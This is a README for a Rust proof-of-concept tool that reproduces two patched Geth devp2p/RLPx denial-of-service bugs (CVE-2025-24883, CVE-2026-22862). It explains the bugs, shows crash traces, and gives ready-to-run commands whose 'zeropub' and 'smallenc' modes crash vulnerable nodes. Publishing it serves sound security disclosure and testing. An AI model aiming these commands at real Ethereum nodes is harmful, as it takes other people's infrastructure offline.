<!--
SPDX-FileCopyrightText: 2026 Ledger SAS

SPDX-License-Identifier: MIT
-->

# geth-over-it

Reproduce Geth (go-ethereum) vulnerabilities related to devp2p (RLPx) protocol.

This project performs a handshake using Ethereum's [devp2p (RLPx) protocol](https://github.com/ethereum/devp2p/blob/bc76b9809a30e6dc5c8dcda996273f0f9bcf7108/rlpx.md).
An Ethereum client such as [Geth](https://github.com/ethereum/go-ethereum) exposes the protocol to TCP port 30303 by default.

## Vulnerabilities

Over the years, several vulnerabilities affecting devp2p were published.
This repository contains proof-of-concept exploits for 2 vulnerabilities.

### 1. CVE-2025-24883

[CVE-2025-24883](https://github.com/ethereum/go-ethereum/security/advisories/GHSA-q26p-9cq4-7fc2) "DoS via malicious p2p message" was patched in [Geth 1.14.13 (2025-01-30)](https://github.com/ethereum/go-ethereum/releases/tag/v1.14.13).

When an initiator sent an all-zero public key (in its node ID, in the first message of the handshake), Geth crashed (here reproduced using Docker image [`docker.io/ethereum/client-go:v1.14.12`](https://hub.docker.com/layers/ethereum/client-go/v1.14.12/images/sha256-28c5b895420be29737b1e1d3cbcc8bcf1096dd1f8fe7f04dcec3822243306459)):

```text
panic: libsecp256k1 error

goroutine 22168 [running]:
github.com/ethereum/go-ethereum/crypto/secp256k1.CompressPubkey(0x1a1e560?, 0xc00056ba40?)
	github.com/ethereum/go-ethereum/crypto/secp256k1/secp256.go:169 +0x8f
github.com/ethereum/go-ethereum/crypto.CompressPubkey(...)
	github.com/ethereum/go-ethereum/crypto/signature_cgo.go:80
github.com/ethereum/go-ethereum/p2p/enode.Secp256k1.EncodeRLP({{0x7ff4020f7c78, 0xc00021fb30}, 0xc00056b7a0, 0xc00056b7c0}, {0x202e160, 0xc0007e4960})
	github.com/ethereum/go-ethereum/p2p/enode/idscheme.go:100 +0x37
github.com/ethereum/go-ethereum/rlp.makeEncoderWriter.func1({0x1a1e560?, 0xc00056ba20?, 0xc0004cd3e0?}, 0xc0007e4960)
	github.com/ethereum/go-ethereum/rlp/encode.go:414 +0x8f
github.com/ethereum/go-ethereum/rlp.makePtrWriter.func1({0x19c2220?, 0xc00056ba20?, 0x19c2220?}, 0xc0007e4960)
	github.com/ethereum/go-ethereum/rlp/encode.go:403 +0xb4
github.com/ethereum/go-ethereum/rlp.(*encBuffer).encode(0xc0007e4960, {0x19c2220?, 0xc00056ba20?})
	github.com/ethereum/go-ethereum/rlp/encbuffer.go:215 +0xf0
github.com/ethereum/go-ethereum/rlp.EncodeToBytes({0x19c2220, 0xc00056ba20})
	github.com/ethereum/go-ethereum/rlp/encode.go:81 +0xab
github.com/ethereum/go-ethereum/p2p/enr.(*Record).Set(0xc0007e4aa0, {0x202f220, 0xc00056ba20})
	github.com/ethereum/go-ethereum/p2p/enr/enr.go:151 +0x58
github.com/ethereum/go-ethereum/p2p/enode.signV4Compat(0xc0007e4aa0, 0x202f200?)
	github.com/ethereum/go-ethereum/p2p/enode/idscheme.go:134 +0x25
github.com/ethereum/go-ethereum/p2p/enode.NewV4(0xc00056ba20, {0xc000716c4c, 0x10, 0x10}, 0x8f76, 0x8f76)
	github.com/ethereum/go-ethereum/p2p/enode/urlv4.go:96 +0xd4
github.com/ethereum/go-ethereum/p2p.nodeFromConn(0xc00056ba20, {0x2047cd0?, 0xc0000ea0d8?})
	github.com/ethereum/go-ethereum/p2p/server.go:1032 +0x67
github.com/ethereum/go-ethereum/p2p.(*Server).setupConn(0xc000350b08, 0xc000b74d20, 0x0)
	github.com/ethereum/go-ethereum/p2p/server.go:996 +0x3c5
github.com/ethereum/go-ethereum/p2p.(*Server).SetupConn(0xc000350b08, {0x2047cd0, 0xc0000ea0d8}, 0x4, 0x0)
	github.com/ethereum/go-ethereum/p2p/server.go:958 +0x177
github.com/ethereum/go-ethereum/p2p.(*Server).listenLoop.func2()
	github.com/ethereum/go-ethereum/p2p/server.go:922 +0x2f
created by github.com/ethereum/go-ethereum/p2p.(*Server).listenLoop in goroutine 22091
	github.com/ethereum/go-ethereum/p2p/server.go:921 +0x405
```

This was fixed in [Pull Request #31100](https://github.com/ethereum/go-ethereum/pull/31100) merged as [commit `fa9a2ff8687e` ("crypto: add IsOnCurve check (#31100)")](https://github.com/ethereum/go-ethereum/commit/fa9a2ff8687ec9efe57b4b9833d5590d20f8a83f) and backported to 1.14.13 in [commit 159fb1a1db55 ("crypto: add IsOnCurve check (#31100)")](https://github.com/ethereum/go-ethereum/commit/159fb1a1db551c544978dc16a5568a4730b4abf3).

### 2. CVE-2026-22862

[CVE-2026-22862](https://github.com/ethereum/go-ethereum/security/advisories/GHSA-mr7q-c9w9-wh4h) "DoS via malicious p2p message" was patched in [Geth 1.16.8 (2026-01-13)](https://github.com/ethereum/go-ethereum/releases/tag/v1.16.8).

When the initiator sends an encrypted message in the devp2p handshake, it is using an algorithm called [ECIES](https://en.wikipedia.org/wiki/Integrated_Encryption_Scheme#Formal_description_of_ECIES).
The emitted packet contains an ephemeral public key, a message encrypted using AES128-CTR and a MAC tag computed using HMAC-SHA256.
The encryption uses a 16-byte Initialisation Vector (IV), provided before the ciphertext.

The protocol specification details this in [section ECIES Encryption](https://github.com/ethereum/devp2p/blob/bc76b9809a30e6dc5c8dcda996273f0f9bcf7108/rlpx.md#ecies-encryption):

- The encrypted message sent over the wire is `R || iv || c || d`.
- `R = r * G` is an elliptic curve public key generated from a random number `r`.
- `iv` is the Initialisation Vector.
- `c` is the AES-CTR ciphertext.
- `d` is the HMAC-SHA256 digest.

When an initiator sent 15 bytes or less instead of `iv || c`, Geth tried to extract a 16-byte IV from the message and crashed (here reproduced using Docker image [`docker.io/ethereum/client-go:v1.16.7`](https://hub.docker.com/layers/ethereum/client-go/v1.16.7/images/sha256-9dc2db05933ea9b359b4c07960931ef75f42f8f411018c825eb95d882e82fdc1)):

```text
panic: runtime error: makeslice: len out of range

goroutine 6012 [running]:
github.com/ethereum/go-ethereum/crypto/ecies.symDecrypt(0x310b300, {0xc00049eb40?, 0x200?, 0x10?}, {0xc000c6e443, 0x1, 0x1bd})
	github.com/ethereum/go-ethereum/crypto/ecies/ecies.go:224 +0xbe
github.com/ethereum/go-ethereum/crypto/ecies.(*PrivateKey).Decrypt(0xc000b41a20, {0xc000c6e402, 0x62, 0x1fe}, {0x0, 0x0, 0x0}, {0xc000c6e400, 0x2, 0x200})
	github.com/ethereum/go-ethereum/crypto/ecies/ecies.go:322 +0x530
github.com/ethereum/go-ethereum/p2p/rlpx.(*handshakeState).readMsg(0xc00002e2d0, {0x18b5ce0, 0xc0001d92b0}, 0xc000684780, {0x2260040, 0xc0000cc8a8})
	github.com/ethereum/go-ethereum/p2p/rlpx/rlpx.go:618 +0x405
github.com/ethereum/go-ethereum/p2p/rlpx.(*handshakeState).runRecipient(0xc00002e2d0, {0x7f3d4336a060, 0xc0000cc8a8}, 0xc000684780)
	github.com/ethereum/go-ethereum/p2p/rlpx/rlpx.go:416 +0xd5
github.com/ethereum/go-ethereum/p2p/rlpx.(*Conn).Handshake(0xc0000f2a00, 0xc000684780)
	github.com/ethereum/go-ethereum/p2p/rlpx/rlpx.go:309 +0x14e
github.com/ethereum/go-ethereum/p2p.(*rlpxTransport).doEncHandshake(0xc000408380, 0xc000684780)
	github.com/ethereum/go-ethereum/p2p/transport.go:131 +0x65
github.com/ethereum/go-ethereum/p2p.(*Server).setupConn(0xc0003ce848, 0xc00095c120, 0x0)
	github.com/ethereum/go-ethereum/p2p/server.go:911 +0x354
github.com/ethereum/go-ethereum/p2p.(*Server).SetupConn(0xc0003ce848, {0x227b650, 0xc0000cc8a8}, 0x4, 0x0)
	github.com/ethereum/go-ethereum/p2p/server.go:879 +0x173
github.com/ethereum/go-ethereum/p2p.(*Server).listenLoop.func2()
	github.com/ethereum/go-ethereum/p2p/server.go:843 +0x2f
created by github.com/ethereum/go-ethereum/p2p.(*Server).listenLoop in goroutine 8385
	github.com/ethereum/go-ethereum/p2p/server.go:842 +0x3df
```

This was fixed in [commit 3b17e782747f ("crypto/ecies: use aes blocksize")](https://github.com/ethereum/go-ethereum/commit/3b17e782747fcd2cf06622324f3d48ad91f64ab3) and backported to 1.16.8 in [commit 638741b082be ("crypto/ecies: use aes blocksize")](https://github.com/ethereum/go-ethereum/commit/638741b082bec27b94034d43af93269dad665606).

## Usage

To run `geth-over-it`, you need:

- [Rust](https://rust-lang.org/) stable toolchain. This was tested with Rust stable 1.94.0 on x86_64.
- A vulnerable Geth client. For example to run Geth 1.16.7 locally, this command can be used (with [Podman](https://podman.io/)):

```sh
podman run --rm -p 127.0.0.1:30303:30303 docker.io/ethereum/client-go:v1.16.7 --nodiscover
```

- The Node ID of the client. This information is located in the enode. For example if the client displays:

```text
INFO [03-19|13:52:50.101] Started P2P networking                   self="enode://2aa3b22171a41a4e35bdc29f072a3fd0c17ad5b2508ba992f2b9db30dbd492ad3ece9e2fa1da4ccfb348916e453da4916a932679ce9cee05599a43302e7d3325@127.0.0.1:30303?discport=0"
```

... the Node ID is `2aa3b22171a41a4e35bdc29f072a3fd0c17ad5b2508ba992f2b9db30dbd492ad3ece9e2fa1da4ccfb348916e453da4916a932679ce9cee05599a43302e7d3325`.

With this, running `geth-over-it` can be done with:

```sh
git clone https://github.com/Ledger-Donjon/geth-over-it
cd geth-over-it
cargo build --release
cargo run --release -- -e 127.0.0.1:30303 \
	-n 2aa3b22171a41a4e35bdc29f072a3fd0c17ad5b2508ba992f2b9db30dbd492ad3ece9e2fa1da4ccfb348916e453da4916a932679ce9cee05599a43302e7d3325 \
	info
```

This should display the received decoded [Hello message](https://github.com/ethereum/devp2p/blob/bc76b9809a30e6dc5c8dcda996273f0f9bcf7108/rlpx.md#hello-0x00):

```text
Protocol version: 5
Client version: Geth/v1.16.7-stable-b9f3a3d9/linux-amd64/go1.24.9
Capabilities: [("eth", 68), ("eth", 69), ("snap", 1)]
Port: 0
Node ID: 2aa3b22171a41a4e35bdc29f072a3fd0c17ad5b2508ba992f2b9db30dbd492ad3ece9e2fa1da4ccfb348916e453da4916a932679ce9cee05599a43302e7d3325
```

### Global options

| Option | Short | Default | Description |
|--------|--------|---------|-------------|
| `--endpoint` | `-e` | `127.0.0.1:30303` | Target node address (host:port) |
| `--node-id` | `-n` | *(required)* | Remote node ID, 64 bytes in hexadecimal |
| `--socks-proxy` | | | Optional SOCKS5 proxy to use to connect to the node (e.g. to use with `ssh -D 1080`) |

### Commands

#### `info`

Perform an devp2p handshake and print the content of the [Hello message](https://github.com/ethereum/devp2p/blob/bc76b9809a30e6dc5c8dcda996273f0f9bcf7108/rlpx.md#hello-0x00).
No vulnerability is exploited with this command.

```sg
cargo run --release -- -e $IP:$PORT -n $NODE_ID_HEX info
```

Possible outputs:

```text
Protocol version: 5
Client version: Geth/v1.16.7-stable-b9f3a3d9/linux-amd64/go1.24.9
Capabilities: [("eth", 68), ("eth", 69), ("snap", 1)]
Port: 0
Node ID: 2aa3b22171a41a4e35bdc29f072a3fd0c17ad5b2508ba992f2b9db30dbd492ad3ece9e2fa1da4ccfb348916e453da4916a932679ce9cee05599a43302e7d3325
```

... when the remote node accepted the connection and sent its Hello message.


```text
Failed to connect to 127.0.0.1:30303: Connection refused (os error 111)
```

... when the remote node refused the connection.

```text
Received unknown error: TCP reception of "auth ack size" failed: timed out
```

... when the remote node accepted the TCP connection but did not send anything.

```text
RLPx handshake failed with error: unexpected first message: received Disconnect message with reason 0x04 (too many peers)
```

... when the remote node sent a [Disconnect message](https://github.com/ethereum/devp2p/blob/bc76b9809a30e6dc5c8dcda996273f0f9bcf7108/rlpx.md#disconnect-0x01) instead of a Hello message.
This is a polite way to indicate the connection was rejected.

---

#### `zeropub`

Send a handshake message containing an all-zero public key.
If the remote node is vulnerable to [CVE-2025-24883](https://github.com/ethereum/go-ethereum/security/advisories/GHSA-q26p-9cq4-7fc2), it will crash.

```sh
cargo run --release -- -e $IP:$PORT -n $NODE_ID_HEX zeropub
```

Possible outputs:

```text
Remote node rejected the authentication message (not vulnerable?)
```

... when the remote node is not vulnerable or the Node ID is wrong.

```text
Crashed remote node (IO error early eof)
```

... when the remote node replied to the authentication message and closed the connection right after, probably because it crashed.

---

#### `smallenc`

Send a handshake message containing a small encrypted payload.
If the remote node is vulnerable to [CVE-2026-22862](https://github.com/ethereum/go-ethereum/security/advisories/GHSA-mr7q-c9w9-wh4h), it will crash.

| Option | Short | Default | Description |
|--------|--------|---------|-------------|
| `--payload` | `-p` | `00` | Payload in hexadecimal |

```bash
cargo run --release -- -e $IP:$PORT -n $NODE_ID_HEX smallenc
```

Possible outputs:

```text
Remote node closed connection (crashed or not vulnerable)
```

... when the remote node closed the connection, either because it crashed or because it rejected it due to the fact it is invalid.
